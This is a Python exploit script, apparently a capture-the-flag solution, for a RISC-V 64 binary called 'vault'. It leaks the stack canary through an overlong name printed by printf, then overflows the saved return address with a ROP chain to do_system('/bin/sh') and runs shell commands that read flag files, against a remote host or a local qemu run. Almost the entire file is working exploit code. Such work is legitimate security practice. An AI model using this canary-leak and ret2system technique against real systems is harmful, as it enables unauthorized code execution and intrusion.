#!/usr/bin/env python3
"""PWN#Epsilon (vault) - RISC-V 64 stack overflow -> ret2system.

Static non-PIE riscv64 binary. `vault()` reads 0x41 bytes into a 64-byte
stack buffer then printf("Hello, %s") it, leaking the stack canary when the
65th byte clobbers the canary's NUL terminator.  A second read(0x c8) then
overflows saved ra; we restore the canary and ROP to do_system("/bin/sh").
"""
import argparse
import socket
import struct
import subprocess
import sys
import time

GADGET_POP_A0 = 0x4DF9E      # ld a0,0x18(sp); ld ra,0x28(sp); addi sp,sp,0x30; ret
DO_SYSTEM     = 0x10F6A      # glibc do_system(line)
BIN_SH        = 0x52AB8      # "/bin/sh" in .rodata


def p64(x):
    return struct.pack("<Q", x)


class Tube:
    def __init__(self, host=None, port=None, argv=None):
        self.buf = b""
        if host:
            self.s = socket.create_connection((host, port), timeout=10)
            self.s.settimeout(10)
        else:
            self.p = subprocess.Popen(argv, stdin=subprocess.PIPE,
                                      stdout=subprocess.PIPE,
                                      stderr=subprocess.STDOUT)

    def send(self, data):
        if hasattr(self, "s"):
            self.s.sendall(data)
        else:
            self.p.stdin.write(data)
            self.p.stdin.flush()

    def recv_some(self, n=4096, timeout=10):
        if hasattr(self, "s"):
            try:
                self.s.settimeout(timeout)
                d = self.s.recv(n)
            except socket.timeout:
                d = b""
            self.buf += d
            return d
        else:
            import os, select
            r, _, _ = select.select([self.p.stdout], [], [], timeout)
            if not r:
                return b""
            d = os.read(self.p.stdout.fileno(), n)
            self.buf += d
            return d

    def recv_until(self, marker, timeout=10):
        end = time.time() + timeout
        while marker not in self.buf and time.time() < end:
            d = self.recv_some(timeout=max(0.1, end - time.time()))
            if not d and time.time() >= end:
                break
        if marker not in self.buf:
            raise RuntimeError("timeout waiting for %r, got %r" % (marker, self.buf))
        idx = self.buf.index(marker) + len(marker)
        out, self.buf = self.buf[:idx], self.buf[idx:]
        return out

    def recv_available(self, timeout=1.0):
        end = time.time() + timeout
        while time.time() < end:
            d = self.recv_some(timeout=max(0.05, end - time.time()))
            if not d:
                if time.time() >= end:
                    break
        out, self.buf = self.buf, b""
        return out


def exploit(t):
    # --- stage 1: leak canary by overwriting its NUL terminator ---
    t.recv_until(b"Enter your name: ")
    t.send(b"A" * 65)
    t.recv_until(b"Hello, ")
    marker = b"Leave a message for the vault keeper: "
    leak = t.recv_until(marker)[:-len(marker)]
    # printf stopped at the first NUL after the clobbered canary LSB
    print("[*] leak bytes: %s" % leak.hex())
    if len(leak) < 65 + 7:
        raise RuntimeError("short leak (%d bytes)" % len(leak))
    canary = b"\x00" + leak[65:72]
    print("[+] canary: %s" % canary.hex())

    # --- stage 2: overflow saved ra, restore canary, ret2system("/bin/sh") ---
    chain = b"B" * 64 + canary + p64(0xDEADBEEF)
    chain += p64(GADGET_POP_A0)
    chain += p64(0) + p64(0) + p64(0)          # sp+0x00..0x10
    chain += p64(BIN_SH)                        # sp+0x18 -> a0
    chain += p64(0)                             # sp+0x20
    chain += p64(DO_SYSTEM)                     # sp+0x28 -> ra
    assert len(chain) <= 0xC8, len(chain)
    t.send(chain)

    # --- stage 3: shell -> read the flag ---
    time.sleep(0.5)
    t.send(b"echo SHELL_OK; cat /flag/flag.txt 2>/dev/null; cat flag* /flag* "
           b"/home/*/flag* 2>/dev/null; exit\n")
    time.sleep(1.5)
    out = t.recv_available(3.0)
    sys.stdout.write(out.decode("latin-1", "replace"))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host")
    ap.add_argument("--port", type=int)
    ap.add_argument("--binary", default="./v2",
                    help="local binary to run under qemu-riscv64")
    ap.add_argument("--qemu", default="/tmp/opencode/qemu/root/usr/bin/qemu-riscv64")
    a = ap.parse_args()

    def once():
        if a.host:
            t = Tube(host=a.host, port=a.port)
        else:
            t = Tube(argv=[a.qemu, a.binary])
        return exploit(t)

    last = None
    for attempt in range(1, 11):
        try:
            out = once()
        except Exception as e:  # short leak / desync -> fresh connection
            print("[!] attempt %d failed: %s" % (attempt, e))
            last = e
            continue
        import re
        m = re.search(rb"[A-Za-z0-9_]+\{[^}\n]+\}", out)
        if b"SHELL_OK" in out and m:
            print("[+] FLAG: %s" % m.group().decode())
            return
        print("[!] attempt %d: no flag in output" % attempt)
    raise SystemExit("exploit failed: %s" % last)


if __name__ == "__main__":
    main()
